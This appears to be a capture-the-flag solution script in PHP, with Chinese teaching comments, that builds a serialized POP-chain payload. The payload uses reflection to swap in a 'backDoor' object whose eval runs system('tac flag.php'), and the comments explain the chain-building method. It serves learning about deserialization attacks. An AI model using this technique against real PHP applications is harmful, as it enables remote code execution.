
<?php
class ctfShowUser{
private $username='xxxxxx';
private $password='xxxxxx';
private $isVip=true;
private $class = 'info';
 
public function __construct(){
$this->class=new info();
}
public function login($u,$p){
return $this->username===$u&&$this->password===$p;
}
public function __destruct(){
$this->class->getInfo(); // 2 backDoor
}
}
class info{
private $user='xxxxxx';
public function getInfo(){
return $this->user;
}
}
 
class backDoor{
private $code = "system('tac flag.php');";
public function getInfo(){
eval($this->code);  // 1 system
}
}
 
$b = new backDoor();
$c = new ctfShowUser();
 
$reflection = new ReflectionClass($c);
$property = $reflection->getProperty('class');
$property->setAccessible(true);
$property->setValue($c, $b);
 
echo urlencode(serialize($c));
echo "\n";  
/*
$reflection = new ReflectionClass($c);
// ReflectionClass对象就像一面"镜子"，可以查看$c对象的所有内部结构
// 包括：属性、方法、常量、命名空间等
$property = $reflection->getProperty('class');
// 获取名为'class'的属性对象
// 这相当于拿到了一把操作这个属性的"钥匙"
$property->setAccessible(true);
// 关键步骤：打开这把锁，允许外部访问
// 默认情况下，private属性对外部代码是"锁着"的
// setAccessible(true)就是"开锁"
$property->setValue($c, $b);
// 现在可以使用"钥匙"修改属性值了
// 将$c对象的class属性设置为$b（backDoor对象）
以上就是反射，可以修改私有属性
*/
/*
关于pop链：
把所有类复制过来
找eval、flag这些危险函数和关键字样（这就是链尾）
给链尾的值赋上system之类的
然后看什么类用了eval、flag所在的类，
就把每个用到的列和要序列化的列像下面一样
$b = new backDoor();
*/
?>
